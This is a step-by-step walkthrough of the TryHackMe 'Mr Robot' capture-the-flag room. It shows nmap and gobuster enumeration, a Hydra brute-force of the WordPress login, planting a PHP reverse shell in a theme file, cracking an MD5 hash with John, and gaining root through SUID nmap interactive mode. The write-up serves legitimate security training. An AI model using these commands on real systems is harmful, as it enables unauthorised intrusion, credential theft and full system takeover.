# TryHackMe: Mr Robot CTF — Walkthrough

# TryHackMe: Mr Robot CTF — Walkthrough

**Difficulty:** Medium
**Category:** WordPress, Hydra Brute-Force, Reverse Shell, John the Ripper, SUID/GTFOBins Privilege Escalation

---

## Step 1: Nmap Scan

Run a full port scan to identify open services.

```bash
nmap -sC -sV -p- <target-ip>
```

**Results:** HTTP (WordPress site) and other standard web ports open.

---

## Step 2: Directory Enumeration with Gobuster

Enumerate hidden directories and files on the web server:

```bash
gobuster dir -u http://<target-ip> -w /usr/share/wordlists/dirb/common.txt
```

This reveals a **WordPress login page** and a `robots.txt` file.

---

## Step 3: Checking robots.txt

Browse to:

```bash
http://<target-ip>/robots.txt
```

It contains two entries:

- A reference to `key-1-of-3.txt` (**key1**)
- A file called `fsocity.dic` — a **wordlist**

Download both:

```bash
wget http://<target-ip>/key-1-of-3.txt
wget http://<target-ip>/fsocity.dic
```

---

## Step 4: Cracking WordPress Login with Hydra

Using the `fsocity.dic` wordlist against the WordPress login (with the known username `elliot` from earlier site info), brute-force the login:

```bash
hydra -l elliot -P fsocity.dic <target-ip> http-post-form "/wp-login.php:log=^USER^&pwd=^PASS^:Invalid username"
```

Hydra returns valid WordPress admin credentials.

---

## Step 5: Getting Code Execution via WordPress Editor

Log into the WordPress admin panel with the cracked credentials. WordPress allows editing theme files directly from the dashboard (**Appearance → Editor**).

Edit the theme's `archive.php` and paste in a PHP reverse shell payload — using a shell generator like [**revshell.com**](http://revshell.com/) to build one pointed at your listener IP and port.

Save the file — this saves the PHP reverse shell onto the target's filesystem.

---

## Step 6: Catching the Reverse Shell

Start a listener:

```bash
nc -lvnp <port>
```

Trigger the payload by visiting the modified theme file in the browser (e.g. `http://<target-ip>/wp-content/themes/<theme>/archive.php`).

The listener catches a reverse shell as the web server user (`www-data` / `daemon`).

Stabilize the shell as needed:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

---

## Step 7: Finding the Password Hash

While exploring the filesystem, locate a file containing an **MD5 password hash** belonging to the user `robot` (commonly `/home/robot/password.raw-md5`).

```bash
cat /home/robot/password.raw-md5
```

---

## Step 8: Cracking the Hash with John

Save the hash to a file and crack it:

```bash
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

John recovers the plaintext password for `robot`.

---

## Step 9: Switching to the robot User

```bash
su robot
```

Enter the cracked password. Grab the second flag:

```bash
cat key-2-of-3.txt
```

---

## Step 10: Finding SUID Binaries

Enumerate SUID binaries to find a privilege escalation path:

```bash
find / -perm +6000 2>/dev/null | grep '/bin/'
```

This turns up `nmap` with the SUID bit set — an older version of `nmap` that supports interactive mode.

---

## Step 11: Exploiting SUID `nmap` via GTFOBins

Checking [GTFOBins](https://gtfobins.github.io/gtfobins/nmap/) for `nmap` under the **SUID** entry gives the escalation method:

```bash
nmap --interactive
nmap> !sh
```

This drops into a root shell.

---

## Step 12: Root Flag

With root access, read the final flag:

```bash
cat /root/key-3-of-3.txt
```